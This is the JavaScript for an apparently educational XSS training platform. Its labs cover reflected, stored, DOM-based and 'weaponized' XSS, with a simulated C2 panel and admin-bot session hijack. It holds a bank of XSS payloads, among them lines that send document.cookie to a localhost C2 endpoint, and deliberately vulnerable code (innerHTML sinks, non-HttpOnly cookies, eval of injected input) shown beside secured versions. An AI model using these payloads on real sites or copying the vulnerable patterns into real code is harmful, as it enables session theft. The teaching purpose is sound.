// ==========================================================================
// XSS PLATFORM STATE & CONSTANTS
// ==========================================================================
const state = {
  currentSlide: 1,
  activeLab: 'reflected',
  isSecure: false,
  comments: [
    { user: 'Akash_Deep', comment: 'Great start to the project team! The agenda looks solid.' },
    { user: 'Manoj_G', comment: 'Excellent lab structures. Looking forward to demonstrating this to the class.' }
  ],
  stolenCookies: [],
  c2Logs: [
    { type: 'info', text: '[+] C2 Listener initiated on port 8080. Awaiting exfiltrations...' }
  ],
  adminSessionHijacked: false,
  botProgressInterval: null,
  botProgressVal: 0,
  botState: 'idle' // 'idle' or 'working'
};

// Simulated Session cookies
const attackerCookie = "user_role=attacker; user_id=G25AIT2124; session_token=ATTACKER_SESSION_98231";
const adminCookie = "admin_role=superuser; security_clearance=executive; session_token=IITJ_ADMIN_SECURE_TOKEN_5dd51e3a88dd";

// ==========================================================================
// CODE COMPARISONS DATABASE
// ==========================================================================
const codeComparisons = {
  reflected: {
    vuln: `// VULNERABLE: Direct echo inside HTML template
app.get('/search', (req, res) => {
  const query = req.query.q || '';
  // UNSAFE: Injecting raw variable straight into response stream
  res.send(\`
    <div class="results">
      <h3>Search Results for: \${query}</h3>
    </div>
  \`);
});`,
    safe: `// SECURED: Contextual output encoding
app.get('/search', (req, res) => {
  const query = req.query.q || '';
  
  // SAFE: HTML Entity encoding converts < to &lt;
  const safeQuery = escapeHTML(query);
  
  res.send(\`
    <div class="results">
      <h3>Search Results for: \${safeQuery}</h3>
    </div>
  \`);
});

function escapeHTML(str) {
  return str.replace(/&/g, "&amp;")
            .replace(/</g, "&lt;")
            .replace(/>/g, "&gt;")
            .replace(/"/g, "&quot;")
            .replace(/'/g, "&#x27;");
}`
  },
  stored: {
    vuln: `// VULNERABLE: Direct storage rendering via innerHTML
function loadComments() {
  fetch('/api/comments')
    .then(r => r.json())
    .then(comments => {
      comments.forEach(c => {
        // UNSAFE: innerHTML compiles input strings as code
        commentBox.innerHTML += \`
          <div class="comment">
            <strong>\${c.user}</strong>: \${c.text}
          </div>
        \`;
      });
    });
}`,
    safe: `// SECURED: Safe DOM Creation
function loadComments() {
  fetch('/api/comments')
    .then(r => r.json())
    .then(comments => {
      comments.forEach(c => {
        const div = document.createElement('div');
        div.className = 'comment';
        
        const userSpan = document.createElement('strong');
        // SAFE: textContent treats inputs as pure strings
        userSpan.textContent = c.user + ": "; 
        
        const textNode = document.createTextNode(c.text);
        
        div.appendChild(userSpan);
        div.appendChild(textNode);
        commentBox.appendChild(div);
      });
    });
}`
  },
  dom: {
    vuln: `// VULNERABLE: Unsafe client sinks (innerHTML)
window.addEventListener('hashchange', () => {
  const hash = window.location.hash;
  if (hash.includes('user=')) {
    const username = decodeURIComponent(hash.split('user=')[1]);
    // UNSAFE SINK: innerHTML parses raw location data as script code
    document.getElementById('user-span').innerHTML = username;
  }
});`,
    safe: `// SECURED: Safe client sinks (textContent)
window.addEventListener('hashchange', () => {
  const hash = window.location.hash;
  if (hash.includes('user=')) {
    const username = decodeURIComponent(hash.split('user=')[1]);
    // SECURE SINK: textContent prevents character execution
    document.getElementById('user-span').textContent = username;
  }
});`
  },
  weaponized: {
    vuln: `// VULNERABLE: Exposing sessions & vulnerable templates
// Server-Side Cookie setup
res.cookie('session_token', 'IITJ_ADMIN_SECURE_TOKEN', {
  // UNSAFE: HttpOnly is false, allowing scripts to read cookie
  httpOnly: false, 
  secure: true
});

// Attacker Payload Stored in Ticketing DB
// <script>
//   new Image().src = "http://localhost:8080/c2?cookie=" + document.cookie;
// </script>`,
    safe: `// SECURED: Locking down cookies & strict CSP
// 1. Enforcing server-side cookie flags
res.cookie('session_token', 'IITJ_ADMIN_SECURE_TOKEN', {
  httpOnly: true, // SECURE: Blocks access from client JavaScript
  secure: true,
  sameSite: 'strict'
});

// 2. Establishing Content Security Policy (CSP) Headers
res.setHeader(
  'Content-Security-Policy', 
  "default-src 'self'; script-src 'self'; object-src 'none';"
);`
  }
};

// ==========================================================================
// PAYLOADS BANK DATABASE
// ==========================================================================
const payloadBank = {
  reflected: [
    { name: 'Standard Alert XSS', code: `<script>alert("XSS")</script>` },
    { name: 'Img tag Error trigger', code: `<img src="invalid-img.jpg" onerror="alert('Reflected XSS via image error!')">` },
    { name: 'Inline Javascript trigger', code: `<svg onload="alert('XSS execution via SVG!')">` }
  ],
  stored: [
    { name: 'Persistent Cookie stealing mockup', code: `<script>showNotification("Harvesting session data...", "warning"); console.log("Stolen session cookie: " + document.cookie);</script>` },
    { name: 'Dynamic Page Defacement', code: `<script>document.getElementById("stored-comments-container").style.background="#ffe6e6"; document.getElementById("stored-comments-container").style.border="2px solid red"; showNotification("Comments board defaced!", "error");</script>` },
    { name: 'Image element hijack', code: `<img src="x" onerror="showNotification('Persistent comment executed automatically!', 'error')">` }
  ],
  dom: [
    { name: 'Standard Hash Exploit', code: `<img src=x onerror="showNotification('DOM XSS Executed!', 'error')">` },
    { name: 'SVG Hash Trigger', code: `<svg onload="showNotification('DOM script injected!', 'info')">` }
  ],
  weaponized: [
    { name: 'Cookie exfiltration payload', code: `<script>new Image().src="http://localhost:8080/c2?cookie="+encodeURIComponent(document.cookie); showNotification("Stolen Admin session cookie exfiltrating to ShadowC2 server...", "info");</script>` },
    { name: 'Silent exfiltration network call', code: `<script>fetch("http://localhost:8080/c2?cookie="+document.cookie); showNotification("ShadowC2 API Listener logged Admin credentials!", "info");</script>` }
  ]
};

// ==========================================================================
// CORE LAYOUTS & NAVIGATION CONTROLLER
// ==========================================================================
document.addEventListener('DOMContentLoaded', () => {
  // Nav Switcher
  const tabs = document.querySelectorAll('.nav-tab');
  tabs.forEach(tab => {
    tab.addEventListener('click', () => {
      // Toggle nav
      tabs.forEach(t => t.classList.remove('active'));
      tab.classList.add('active');

      // Toggle panels
      const targetId = tab.getAttribute('data-tab');
      document.querySelectorAll('.tab-panel').forEach(p => p.classList.remove('active'));
      document.getElementById(targetId).classList.add('active');

      // Refresh console sizing or status if transitioning
      if (targetId === 'labs-tab') {
        updateConsoleHeader();
        syncAddressBar();
        populatePayloads();
        updateCodeComparer();
        updateAttackFlowGraph('init');
      } else if (targetId === 'report-tab') {
        syncReportData();
      }
    });
  });

  // Presentation Slider controls
  initializeSlides();

  // Labs Switcher
  const labSelectors = document.querySelectorAll('.lab-selector');
  labSelectors.forEach(sel => {
    sel.addEventListener('click', () => {
      labSelectors.forEach(s => s.classList.remove('active'));
      sel.classList.add('active');

      state.activeLab = sel.getAttribute('data-lab');
      syncAddressBar();
      populatePayloads();
      updateCodeComparer();
      updateAttackFlowGraph('init');

      // Switch active viewport lab content
      document.querySelectorAll('.viewport-lab-content').forEach(c => c.classList.remove('active'));
      const activeViewport = document.getElementById(`sandbox-${state.activeLab}`);
      activeViewport.classList.add('active');

      logConsole(`Switched sandbox domain environment to: ${state.activeLab.toUpperCase()} lab namespace.`, 'system');
    });
  });

  // Jump from Slide Directly to Lab
  document.querySelectorAll('.jump-to-lab').forEach(btn => {
    btn.addEventListener('click', () => {
      const targetLab = btn.getAttribute('data-lab');
      const labTabButton = document.querySelector('[data-tab="labs-tab"]');
      labTabButton.click();

      const labSelector = document.querySelector(`.lab-selector[data-lab="${targetLab}"]`);
      if (labSelector) labSelector.click();
    });
  });

  // Shield Vulnerability vs Safe Control switches
  const btnVuln = document.getElementById('toggle-vuln');
  const btnSafe = document.getElementById('toggle-safe');
  const shieldDetails = document.getElementById('shield-active-details');

  btnVuln.addEventListener('click', () => {
    btnVuln.classList.add('active');
    btnSafe.classList.remove('active');
    state.isSecure = false;
    shieldDetails.className = 'shield-desc border-rose bg-rose-trans';
    shieldDetails.innerHTML = `
      <strong class="text-rose"><i class="fa-solid fa-triangle-exclamation"></i> Shield Inactive</strong><br>
      Raw user variables directly appended inside document templates (\`innerHTML\` or direct eco) without filters.
    `;
    logConsole("Application Security shielding: DISABLED. Entering raw vulnerable template parsing state.", "warn");
    updateCodeComparer();
    updateAttackFlowGraph('init');
  });

  btnSafe.addEventListener('click', () => {
    btnSafe.classList.add('active');
    btnVuln.classList.remove('active');
    state.isSecure = true;
    shieldDetails.className = 'shield-desc border-emerald bg-emerald-trans';
    shieldDetails.innerHTML = `
      <strong class="text-emerald"><i class="fa-solid fa-shield"></i> Shield Active</strong><br>
      HTML contextual escaping enabled. Client DOM nodes use strict text bindings (\`textContent\`).
    `;
    logConsole("Application Security shielding: ENABLED. Context-aware HTML Escaping & safe text binding activated.", "safe");
    updateCodeComparer();
    updateAttackFlowGraph('secured');
  });

  // Simulated browser cookie context depending on active user/vulnerable roles
  updateVirtualCookieContext();

  // Initialize Lab Functions
  initReflectedLab();
  initStoredLab();
  initDomLab();
  initWeaponizedLab();

  // Collapsible browser console drawer
  const consoleHeader = document.getElementById('console-header-btn');
  const consoleDrawer = document.getElementById('browser-console');
  const consoleArrow = document.getElementById('console-toggle-arrow');

  consoleHeader.addEventListener('click', () => {
    consoleDrawer.classList.toggle('expanded');
    if (consoleDrawer.classList.contains('expanded')) {
      consoleArrow.innerHTML = '<i class="fa-solid fa-chevron-down"></i>';
    } else {
      consoleArrow.innerHTML = '<i class="fa-solid fa-chevron-up"></i>';
    }
  });

  // Print/Reset Report buttons
  initReportGenerator();

  // Populate Default State elements
  syncReportData();
});

// ==========================================================================
// TOASTS & SIMULATED POPUPS WRAPPERS
// ==========================================================================
function showNotification(message, type = 'success') {
  const container = document.getElementById('toast-container');
  const toast = document.createElement('div');
  toast.className = `toast-alert ${type}`;
  
  let icon = '<i class="fa-solid fa-circle-check"></i>';
  if (type === 'info') icon = '<i class="fa-solid fa-circle-info"></i>';
  if (type === 'warning') icon = '<i class="fa-solid fa-triangle-exclamation"></i>';
  if (type === 'error') icon = '<i class="fa-solid fa-skull-crossbones"></i>';

  toast.innerHTML = `${icon} <span>${message}</span>`;
  container.appendChild(toast);

  // Auto remove toast
  setTimeout(() => {
    toast.style.animation = 'slideInRight 0.3s reverse forwards';
    setTimeout(() => toast.remove(), 300);
  }, 4000);
}

// Trigger simulated custom JS Alert
function triggerSimulatedAlert(message, cookieContext = null) {
  const modal = document.getElementById('simulated-alert');
  const msgEl = document.getElementById('alert-message');
  const originEl = document.getElementById('alert-origin');
  const cookieEl = document.getElementById('alert-cookie');

  msgEl.textContent = message;
  originEl.textContent = `https://sandbox.local/${state.activeLab}.php`;
  cookieEl.textContent = cookieContext || (state.isSecure ? "Protected (HttpOnly)" : document.cookie || attackerCookie);

  modal.classList.remove('hidden');

  logConsole(`[XSS ALERT FIRED] Message: "${message}"`, 'exec');
  updateAttackFlowGraph('executed');
}

// Alert Close button handler
document.getElementById('alert-close-btn').addEventListener('click', () => {
  document.getElementById('simulated-alert').classList.add('hidden');
});

// Console logging simulator
function logConsole(text, type = 'system') {
  const container = document.getElementById('console-logs-container');
  const line = document.createElement('div');
  line.className = `console-log-line ${type}`;
  
  const timestamp = new Date().toLocaleTimeString();
  line.textContent = `[${timestamp}] ${text}`;
  
  container.appendChild(line);
  container.scrollTop = container.scrollHeight;
}

// Update Dev cookie values on simulated page contexts
function updateVirtualCookieContext() {
  // If isSecure (HttpOnly simulated), document.cookie is empty for scripts
  if (state.isSecure) {
    document.cookie = "";
  } else {
    document.cookie = attackerCookie;
  }
}

// ==========================================================================
// PRESENTATION SLIDES MODULE
// ==========================================================================
function initializeSlides() {
  const slides = document.querySelectorAll('.slide-card');
  const totalSlides = slides.length;
  const currentNumEl = document.getElementById('current-slide-num');
  const prevBtn = document.getElementById('prev-slide-btn');
  const nextBtn = document.getElementById('next-slide-btn');

  function showSlide(index) {
    if (index < 1 || index > totalSlides) return;
    
    slides.forEach(slide => {
      slide.classList.remove('active');
    });

    state.currentSlide = index;
    const targetSlide = document.querySelector(`.slide-card[data-slide="${index}"]`);
    if (targetSlide) targetSlide.classList.add('active');

    currentNumEl.textContent = index;

    // Disabled boundaries
    prevBtn.disabled = index === 1;
    nextBtn.disabled = index === totalSlides;
  }

  prevBtn.addEventListener('click', () => {
    showSlide(state.currentSlide - 1);
  });

  nextBtn.addEventListener('click', () => {
    showSlide(state.currentSlide + 1);
  });

  // Keyboard navigation
  document.addEventListener('keydown', (e) => {
    // Only trigger slides when slides tab is visible
    const slidesTab = document.getElementById('slides-tab');
    if (!slidesTab.classList.contains('active')) return;

    if (e.key === 'ArrowRight' || e.key === 'Space') {
      showSlide(state.currentSlide + 1);
    } else if (e.key === 'ArrowLeft') {
      showSlide(state.currentSlide - 1);
    }
  });

  showSlide(1);
}

// ==========================================================================
// VIRTUAL WEB ADDRESS MANAGER
// ==========================================================================
function syncAddressBar() {
  const addr = document.getElementById('browser-address');
  const lock = document.getElementById('browser-lock-icon');
  const cookieStatus = document.getElementById('browser-cookie-status');

  if (state.activeLab === 'reflected') {
    addr.textContent = 'sandbox.local/search.php?q=Camera';
  } else if (state.activeLab === 'stored') {
    addr.textContent = 'sandbox.local/feedback.php';
  } else if (state.activeLab === 'dom') {
    addr.textContent = 'sandbox.local/dashboard.html#user=Guest';
  } else if (state.activeLab === 'weaponized') {
    addr.textContent = 'sandbox.local/ticketing_system.php';
  }

  // Security Lock styling
  if (state.isSecure) {
    lock.className = 'fa-solid fa-lock text-emerald';
    cookieStatus.textContent = 'Cookie: Secure (HttpOnly)';
    cookieStatus.className = 'badge badge-emerald';
  } else {
    lock.className = 'fa-solid fa-lock-open text-rose';
    cookieStatus.textContent = 'Cookie: Lax (HttpOnly=False)';
    cookieStatus.className = 'badge badge-rose';
  }
}

// Populate payload bank depending on active lab selection
function populatePayloads() {
  const container = document.getElementById('payload-container');
  container.innerHTML = '';

  const activePayloadList = payloadBank[state.activeLab];
  if (!activePayloadList) return;

  activePayloadList.forEach(payload => {
    const btn = document.createElement('button');
    btn.className = 'payload-btn';
    btn.innerHTML = `
      <span class="p-name">${payload.name}</span>
      <span class="p-code">${escapeHtmlEntities(payload.code)}</span>
    `;

    btn.addEventListener('click', () => {
      // Inject payload code inside corresponding textareas/inputs depending on active lab
      if (state.activeLab === 'reflected') {
        document.getElementById('reflected-search-input').value = payload.code;
        showNotification('Reflected payload injected inside search input!', 'info');
      } else if (state.activeLab === 'stored') {
        document.getElementById('stored-comment-input').value = payload.code;
        showNotification('Persistent comment payload loaded!', 'info');
      } else if (state.activeLab === 'dom') {
        // DOM lab reads from url hash directly
        const cleanHash = payload.code;
        window.location.hash = cleanHash;
        document.getElementById('browser-address').textContent = 'sandbox.local/dashboard.html' + cleanHash;
        triggerDomSandboxAction(cleanHash);
      } else if (state.activeLab === 'weaponized') {
        document.getElementById('weapon-ticket-body').value = payload.code;
        showNotification('Cookie harvesting payload loaded in Support Ticket!', 'info');
      }
      logConsole(`Selected quick-payload injected: "${payload.name}" loaded inside target input.`, 'system');
    });

    container.appendChild(btn);
  });
}

// Update code block diff explorer
function updateCodeComparer() {
  const txt = document.getElementById('code-comparer-text');
  const codeTabs = document.querySelectorAll('.code-tab');
  
  let currentViewMode = 'vuln';
  codeTabs.forEach(t => {
    if (t.classList.contains('active')) {
      currentViewMode = t.getAttribute('data-mode');
    }
  });

  // Binds code tab toggler events
  codeTabs.forEach(tab => {
    tab.onclick = () => {
      codeTabs.forEach(t => t.classList.remove('active'));
      tab.classList.add('active');
      updateCodeComparer();
    };
  });

  const labCode = codeComparisons[state.activeLab];
  if (labCode) {
    txt.textContent = labCode[currentViewMode];
  }
}

// Update Flow Step Indicators
function updateAttackFlowGraph(status) {
  const step1 = document.getElementById('visual-step-1');
  const step2 = document.getElementById('visual-step-2');
  const step3 = document.getElementById('visual-step-3');
  const statusLabel = document.getElementById('flow-status');

  if (status === 'init') {
    step1.className = 'visual-step active';
    step2.className = 'visual-step';
    step3.className = 'visual-step';
    statusLabel.textContent = 'Awaiting input payload...';
    statusLabel.className = 'text-yellow';
  } else if (status === 'analyzed') {
    step1.className = 'visual-step';
    step2.className = 'visual-step active';
    step3.className = 'visual-step';
    statusLabel.textContent = 'Input rendered unsafe inside body!';
    statusLabel.className = 'text-rose';
  } else if (status === 'executed') {
    step1.className = 'visual-step executed';
    step2.className = 'visual-step executed';
    step3.className = 'visual-step executed';
    statusLabel.textContent = 'EXPLOIT SUCCESSFUL!';
    statusLabel.className = 'text-rose';
  } else if (status === 'secured') {
    step1.className = 'visual-step secured';
    step2.className = 'visual-step secured';
    step3.className = 'visual-step secured';
    statusLabel.textContent = 'Mitigated by Output Encoding!';
    statusLabel.className = 'text-emerald';
  }
}

function updateConsoleHeader() {
  logConsole("Console listener re-hooked into viewport active namespace.", 'system');
}

// Helper to escape HTML tags for rendering as code preview text
function escapeHtmlEntities(string) {
  return String(string).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

// Custom Script Parsing Evaluator for our mock sandbox outputs
function executeInjectedScripts(rawContent) {
  if (state.isSecure) return; // Completely disabled in secure mode

  // Log in console
  logConsole(`Parsing elements inside browser viewport layout...`, 'system');

  // 1. Evaluate direct Script tag contents if present
  if (rawContent.includes('<script>')) {
    const scriptBlocks = rawContent.split('<script>');
    for (let i = 1; i < scriptBlocks.length; i++) {
      const codeBlock = scriptBlocks[i].split('</script>')[0];
      logConsole(`Compiling inject script blocks...`, 'warn');
      setTimeout(() => {
        try {
          // Direct Evaluation simulation inside safe wrapper context
          eval(codeBlock);
          triggerSimulatedAlert('XSS Script payload executed!', document.cookie || attackerCookie);
        } catch (err) {
          logConsole(`JavaScript compile error: ${err.message}`, 'warn');
        }
      }, 500);
    }
  }

  // 2. Evaluate element event triggers like onerror / onload / onclick
  if (rawContent.includes('onerror=')) {
    const errorBlocks = rawContent.split('onerror="');
    if (errorBlocks.length > 1) {
      const handlerCode = errorBlocks[1].split('"')[0];
      logConsole(`Detected image onerror element event handler. Launching event loop...`, 'warn');
      setTimeout(() => {
        try {
          eval(handlerCode);
          triggerSimulatedAlert('XSS via HTML Event Handler executed!', document.cookie || attackerCookie);
        } catch (err) {
          logConsole(`Event compilation error: ${err.message}`, 'warn');
        }
      }, 500);
    }
  }
}

// ==========================================================================
// LAB 1: REFLECTED XSS LAB ACTIONS
// ==========================================================================
function initReflectedLab() {
  const btn = document.getElementById('reflected-search-btn');
  const input = document.getElementById('reflected-search-input');
  const output = document.getElementById('reflected-output-container');

  function triggerSearch() {
    const val = input.value.trim();
    if (!val) {
      output.textContent = 'Please enter a search query.';
      return;
    }

    logConsole(`GET Request: /search.php?q=${encodeURIComponent(val)}`, 'system');
    updateAttackFlowGraph('analyzed');

    if (state.isSecure) {
      // SECURE: Escaped string output
      output.innerHTML = `Search Results for: <span class="term-safe">${escapeHtmlEntities(val)}</span>`;
      logConsole(`Escaped input returned safely: ${escapeHtmlEntities(val)}`, 'safe');
      updateAttackFlowGraph('secured');
      showNotification('Output securely encoded! Script execution blocked.', 'success');
    } else {
      // VULNERABLE: Direct rendering via innerHTML
      output.innerHTML = `Search Results for: <span class="term-highlight">${val}</span>`;
      logConsole(`Vulnerable raw string rendered inside DOM: "${val}"`, 'warn');
      
      // Parse & evaluate script contexts to trigger alerts
      executeInjectedScripts(val);
    }
  }

  btn.addEventListener('click', triggerSearch);
  input.addEventListener('keydown', (e) => {
    if (e.key === 'Enter') triggerSearch();
  });
}

// ==========================================================================
// LAB 2: STORED XSS LAB ACTIONS
// ==========================================================================
function initStoredLab() {
  const btn = document.getElementById('stored-submit-btn');
  const btnReset = document.getElementById('stored-reset-btn');
  const inputUser = document.getElementById('stored-username-input');
  const inputComment = document.getElementById('stored-comment-input');
  const container = document.getElementById('stored-comments-container');

  function renderComments() {
    container.innerHTML = '';
    
    state.comments.forEach(c => {
      const card = document.createElement('div');
      card.className = 'comment-card';

      if (state.isSecure) {
        // SECURE: Text nodes appending
        const uNode = document.createElement('span');
        uNode.className = 'c-user';
        uNode.textContent = c.user;
        
        const txtNode = document.createTextNode(`: ${c.comment}`);
        
        card.appendChild(uNode);
        card.appendChild(txtNode);
      } else {
        // VULNERABLE: innerHTML dynamic markup rendering
        card.innerHTML = `<span class="c-user">${c.user}</span>: ${c.comment}`;
      }

      container.appendChild(card);
    });

    // Execute scripts in comments list if vulnerable
    if (!state.isSecure) {
      state.comments.forEach(c => {
        executeInjectedScripts(c.comment);
      });
    }
  }

  btn.addEventListener('click', () => {
    const user = inputUser.value.trim() || 'Anonymous';
    const comment = inputComment.value.trim();

    if (!comment) {
      showNotification('Please enter a comment payload.', 'warning');
      return;
    }

    logConsole(`POST API: /api/feedback.php {user: "${user}", comment: "${comment}"}`, 'system');
    updateAttackFlowGraph('analyzed');

    // Add to state DB
    state.comments.push({ user, comment });
    inputComment.value = '';

    renderComments();
    showNotification('Comment posted successfully to local DB!', 'success');
  });

  btnReset.addEventListener('click', () => {
    state.comments = [
      { user: 'Akash_Deep', comment: 'Great start to the project team! The agenda looks solid.' },
      { user: 'Manoj_G', comment: 'Excellent lab structures. Looking forward to demonstrating this to the class.' }
    ];
    renderComments();
    showNotification('Comments database reset completed.', 'info');
    logConsole('Database flushed to initial default values.', 'system');
  });

  renderComments();
}

// ==========================================================================
// LAB 3: DOM-BASED XSS LAB ACTIONS
// ==========================================================================
function initDomLab() {
  // Bind simple set hash buttons
  document.querySelectorAll('.set-dom-hash').forEach(b => {
    b.addEventListener('click', () => {
      const val = b.getAttribute('data-hash');
      window.location.hash = val;
      document.getElementById('browser-address').textContent = 'sandbox.local/dashboard.html#' + val;
      triggerDomSandboxAction(val);
    });
  });
}

function triggerDomSandboxAction(hashString) {
  const nameSpan = document.getElementById('dom-username-span');
  if (!hashString.includes('user=')) return;

  const rawUserVal = hashString.split('user=')[1];
  const decodedUser = decodeURIComponent(rawUserVal);

  logConsole(`JavaScript Engine triggered: window.hashChange events registered.`, 'system');
  updateAttackFlowGraph('analyzed');

  if (state.isSecure) {
    // SECURE: textContent binding
    nameSpan.textContent = decodedUser;
    logConsole(`Secure Client-Side Text Content rendered: ${decodedUser}`, 'safe');
    updateAttackFlowGraph('secured');
    showNotification('Secure DOM API prevented code execution.', 'success');
  } else {
    // VULNERABLE: innerHTML sink
    nameSpan.innerHTML = decodedUser;
    logConsole(`Unsafe dynamic innerHTML parsed location hashes directly: ${decodedUser}`, 'warn');
    
    // Evaluate injection scripts
    executeInjectedScripts(decodedUser);
  }
}

// ==========================================================================
// LAB 4: WEAPONIZED ATTACK CHAIN & BOT WORKERS
// ==========================================================================
function initWeaponizedLab() {
  const btnTabApp = document.querySelector('[data-view="app-view"]');
  const btnTabC2 = document.querySelector('[data-view="c2-view"]');
  const btnTabAdmin = document.querySelector('[data-view="admin-panel"]');

  const btnSubmit = document.getElementById('weapon-submit-btn');
  const tTitle = document.getElementById('weapon-ticket-title');
  const tBody = document.getElementById('weapon-ticket-body');

  const botStatus = document.getElementById('bot-status-indicator');
  const botProgress = document.getElementById('bot-progress');

  // Sub tab view switcher
  const subTabs = document.querySelectorAll('.weapon-tab');
  subTabs.forEach(tab => {
    tab.addEventListener('click', () => {
      subTabs.forEach(t => t.classList.remove('active'));
      tab.classList.add('active');

      const targetView = tab.getAttribute('data-view');
      document.querySelectorAll('.weapon-sub-view').forEach(v => v.classList.remove('active'));
      document.getElementById(`weapon-${targetView}`).classList.add('active');

      if (targetView === 'c2-view') {
        document.getElementById('c2-unread-badge').classList.add('hidden');
      }
    });
  });

  // Submit support ticket - Triggers Simulated Admin Bot Review Thread
  btnSubmit.addEventListener('click', () => {
    const title = tTitle.value.trim();
    const body = tBody.value.trim();

    if (!body) {
      showNotification('Support ticket body cannot be blank!', 'warning');
      return;
    }

    logConsole(`Support Ticket Submitted: "${title}" added to Admin queue.`, 'system');
    showNotification('Ticket submitted to administrator queue successfully!', 'success');
    tBody.value = '';

    // Trigger Admin bot timer
    triggerAdminBotReview(body);
  });
}

function triggerAdminBotReview(ticketBody) {
  const botStatus = document.getElementById('bot-status-indicator');
  const botProgress = document.getElementById('bot-progress');

  if (state.botState === 'working') {
    logConsole('Bot Simulator: Admin queue occupied. Please wait.', 'warn');
    return;
  }

  state.botState = 'working';
  botStatus.textContent = 'Checking new ticket...';
  botStatus.className = 'bot-status working';
  state.botProgressVal = 0;

  // Visual loading bar over 6 seconds
  state.botProgressInterval = setInterval(() => {
    state.botProgressVal += 2;
    botProgress.style.width = `${state.botProgressVal}%`;

    if (state.botProgressVal >= 100) {
      clearInterval(state.botProgressInterval);
      
      // Admin actually views and runs ticket payload contents
      executeAdminTicketAudit(ticketBody);

      // Reset Bot status
      setTimeout(() => {
        botStatus.textContent = 'Idle';
        botStatus.className = 'bot-status green';
        botProgress.style.width = '0%';
        state.botState = 'idle';
      }, 1500);
    }
  }, 100);
}

function executeAdminTicketAudit(ticketBody) {
  logConsole(`[ADMIN BOT SIMULATION] Checking new ticketing documents. Logged Admin Session active.`, 'system');

  if (state.isSecure) {
    logConsole(`[ADMIN BOT SIMULATION] Ticket body safely escaped. Script tags rendered as plain text nodes.`, 'safe');
    showNotification('Admin reviewed ticket safely. No cookies were read.', 'success');
    return;
  }

  // Vulnerable Mode: Script content executes inside Simulated Admin Browser Session
  logConsole(`[ADMIN BOT SIMULATION] Executing ticket contents. Cookies accessible in sandbox scope!`, 'warn');

  // Check if ticket body contains cookie stealing patterns
  if (ticketBody.includes('document.cookie')) {
    // Attack Successful!
    logConsole(`[ATTACK EVENT SUCCESS] Cookie exfiltrated: document.cookie successfully read!`, 'exec');
    
    // Send cookie metadata payload to simulated C2 dashboard logs
    const timestamp = new Date().toLocaleTimeString();
    
    state.c2Logs.push({
      type: 'loot',
      text: `[${timestamp}] Exfil Received from Admin Client Context!`
    });
    
    state.c2Logs.push({
      type: 'success',
      text: `[+] Hijacked Session Token registered: adminCookie`
    });

    state.stolenCookies.push({
      origin: 'sandbox.local/ticketing_system.php',
      ip: '192.168.12.105 (Admin Workstation)',
      cookie: adminCookie,
      userAgent: 'Mozilla/5.0 (Windows NT 10.0; Win64) Chrome/126.0.0.0 SupportOS'
    });

    // Notify user of new C2 alerts
    document.getElementById('c2-unread-badge').classList.remove('hidden');
    showNotification('ShadowC2 listener recorded incoming administrative exfiltration credentials!', 'error');

    // Update C2 displays
    refreshC2ConsoleDisplay();
  } else {
    // Evaluates normal tags but no cookie exfiltrated
    executeInjectedScripts(ticketBody);
    showNotification('Admin reviewed ticket. Content executed, but did not exfiltrate cookies.', 'warning');
  }
}

// Refresh simulated C2 panel logs and harvest lists
function refreshC2ConsoleDisplay() {
  const logContainer = document.getElementById('c2-logs');
  const cookieContainer = document.getElementById('c2-cookies');

  // Render logs
  logContainer.innerHTML = '';
  state.c2Logs.forEach(l => {
    const line = document.createElement('div');
    line.className = `c2-log-entry ${l.type}`;
    line.textContent = l.text;
    logContainer.appendChild(line);
  });
  logContainer.scrollTop = logContainer.scrollHeight;

  // Render harvested cookie loot cards
  cookieContainer.innerHTML = '';
  if (state.stolenCookies.length === 0) {
    cookieContainer.innerHTML = `<div class="no-cookies-msg">No cookies harvested yet. Launch a script payload to steal the admin's session!</div>`;
    return;
  }

  state.stolenCookies.forEach((sc, index) => {
    const card = document.createElement('div');
    card.className = 'stolen-cookie-card';
    card.innerHTML = `
      <div><strong>Host IP:</strong> ${sc.ip}</div>
      <div><strong>Origin Portal:</strong> ${sc.origin}</div>
      <div class="cookie-val-box">${sc.cookie}</div>
      <button class="btn btn-sm btn-accent mt-5 hijack-trigger-btn" data-index="${index}">
        <i class="fa-solid fa-key"></i> Hijack Admin Session
      </button>
    `;

    // Event binding inside loot card to hijack session
    card.querySelector('.hijack-trigger-btn').addEventListener('click', () => {
      // Override player session cookie value with admin cookie
      state.adminSessionHijacked = true;
      document.cookie = adminCookie;
      
      // Update app locks status
      const btnAdminPanelTab = document.getElementById('admin-panel-tab-btn');
      btnAdminPanelTab.removeAttribute('disabled');
      btnAdminPanelTab.click(); // Autoclick tab

      logConsole('[SESSION OVERRIDE SUCCESSFUL] Cookie state hijacked. Admin Internal Area bypassed!', 'success');
      showNotification('Administrative session hijacked successfully! Internal Admin panel unlocked.', 'success');
    });

    cookieContainer.appendChild(card);
  });
}

// ==========================================================================
// TAB 3: REPORT COMPILER & PRINT INTEGRATION
// ==========================================================================
function initReportGenerator() {
  const btnPrint = document.getElementById('btn-print-report');
  const btnReset = document.getElementById('btn-reset-report');

  btnPrint.addEventListener('click', () => {
    // 1. Sync data
    syncReportData();

    // 2. Validate labs checkboxes and alter visibility on print A4 layout
    const chkReflected = document.getElementById('rep-chk-reflected').checked;
    const chkStored = document.getElementById('rep-chk-stored').checked;
    const chkDom = document.getElementById('rep-chk-dom').checked;
    const chkWeaponized = document.getElementById('rep-chk-weaponized').checked;

    toggleReportAuditBlock('audit-reflected-box', chkReflected);
    toggleReportAuditBlock('audit-stored-box', chkStored);
    toggleReportAuditBlock('audit-dom-box', chkDom);
    toggleReportAuditBlock('audit-weaponized-box', chkWeaponized);

    // 3. Trigger printing
    showNotification('Compiling print files... Launching browser print preview panel.', 'info');
    setTimeout(() => {
      window.print();
    }, 500);
  });

  btnReset.addEventListener('click', () => {
    document.getElementById('rep-course-name').value = 'Advanced Web Application & Cyber Security (IITJ-2026)';
    document.getElementById('rep-instructor-name').value = 'Dr. CyberSecurity Faculty Team';
    document.getElementById('rep-institution').value = 'Indian Institute of Technology Jodhpur (IITJ)';
    document.getElementById('rep-date').value = '';

    document.getElementById('rep-chk-reflected').checked = true;
    document.getElementById('rep-chk-stored').checked = true;
    document.getElementById('rep-chk-dom').checked = true;
    document.getElementById('rep-chk-weaponized').checked = true;

    syncReportData();
    showNotification('Report compilation details restored to default parameters.', 'info');
  });
}

// Synchronize inputs dynamically to hidden printable elements
function syncReportData() {
  const course = document.getElementById('rep-course-name').value;
  const instructor = document.getElementById('rep-instructor-name').value;
  const instName = document.getElementById('rep-institution').value;
